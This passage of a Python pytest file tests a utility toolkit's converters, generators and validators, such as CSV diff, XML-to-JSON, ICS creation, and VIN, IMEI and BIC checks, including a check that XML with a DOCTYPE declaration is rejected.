    out = go("permissions-policy", data='camera=(), microphone=*')
    assert "blocked everywhere" in out and "risky" in out


def test_csv_diff():
    out = go("csv-diff", a="id,name,age\n1,Ann,30\n2,Bob,40\n3,Cid,50", b="id,name,age\n1,Ann,31\n3,Cid,50\n4,Dan,20", key="")
    assert "added 1 · removed 1 · changed 1 · unchanged 1" in out
    assert "same rows" in go("csv-diff", a="k,v\n1,a", b="k,v\n1,a", key="k")
    with pytest.raises(ToolError):
        go("csv-diff", a="k,v\n1,a\n1,b", b="k,v\n1,a", key="k")


def test_xml_json():
    out = json.loads(go("xml-json", data='<r a="1"><i>x</i><i>y</i><n k="v">t</n></r>'))
    assert out == {"r": {"@a": "1", "i": ["x", "y"], "n": {"@k": "v", "#text": "t"}}}
    with pytest.raises(ToolError):
        go("xml-json", data='<!DOCTYPE x [<!ENTITY a "b">]><x>&a;</x>')


def test_ip_sort():
    out = go("ip-sort", data="10.0.0.2 1.1.1.1, 10.0.0.2; ::1 [2001:db8::1]:443 999.1.1.1", show="with counts")
    assert "5 found · 4 unique · 2 IPv4 · 2 IPv6" in out
    assert out.index("1.1.1.1") < out.index("10.0.0.2") < out.index("::1")


def test_qr_make_and_ics_make(tmp_path, monkeypatch):
    from ego.tools import generate

    monkeypatch.setattr(generate, "OUTPUT", tmp_path)
    assert "saved:" in go("qr-make", data="hello", save="yes") and list((tmp_path / "qr").glob("*.png"))
    out = go("ics-make", title="Party; now", start="2026-12-24 18:00", duration="90", location="", description="", reminder="15 min")
    assert "DTEND:20261224T193000" in out and "SUMMARY:Party\; now" in out and "TRIGGER:-PT15M" in out
    assert "DTSTART;VALUE=DATE:20261224" in go("ics-make", title="Eve", start="2026-12-24", duration="", location="", description="", reminder="none")
    with pytest.raises(ToolError):
        go("ics-make", title="x", start="tomorrow", duration="60", location="", description="", reminder="none")


def test_vin():
    out = go("vin", vin="1M8GDM9AXKP042788")
    assert "✓ matches" in out and "North America" in out and "1989" in out
    assert "should be X" in go("vin", vin="1M8GDM9A1KP042788")
    with pytest.raises(ToolError):
        go("vin", vin="1M8GDM9AXKP04278O")


def test_imei():
    assert "✓ valid IMEI" in go("imei", imei="490154203237518")
    assert "should end in 8" in go("imei", imei="490154203237519")
    assert "490154203237518" in go("imei", imei="49015420323751")


def test_bic():
    out = go("bic", bic="OTPVHUHB")
    assert "✓ well-formed" in out and "head office" in out
    assert "not an ISO 3166" in go("bic", bic="DEUTQQFF500")
    with pytest.raises(ToolError):
        go("bic", bic="ABC")


def test_iso_week():
    assert "2020-W53-5" in go("iso-week", value="2021-01-01")
    out = go("iso-week", value="2026-W01")
    assert "2025-12-29" in out and "2027-01-03" not in out
    with pytest.raises(ToolError):
        go("iso-week", value="2025-W53")


def test_json_path():
    doc = '{"store": {"book": [{"name": "A", "p": 1}, {"name": "B", "p": 2}], "name": "S"}}'
    assert '"A"' in go("json-path", data=doc, path="$.store.book[0].name")
    assert "3 matches" in go("json-path", data=doc, path="$..name")
    assert '"B"' in go("json-path", data=doc, path="$.store.book[-1]['name']")
    assert "No match" in go("json-path", data=doc, path="$.nope")
    with pytest.raises(ToolError):
        go("json-path", data=doc, path="$.store[?(@.p)]")
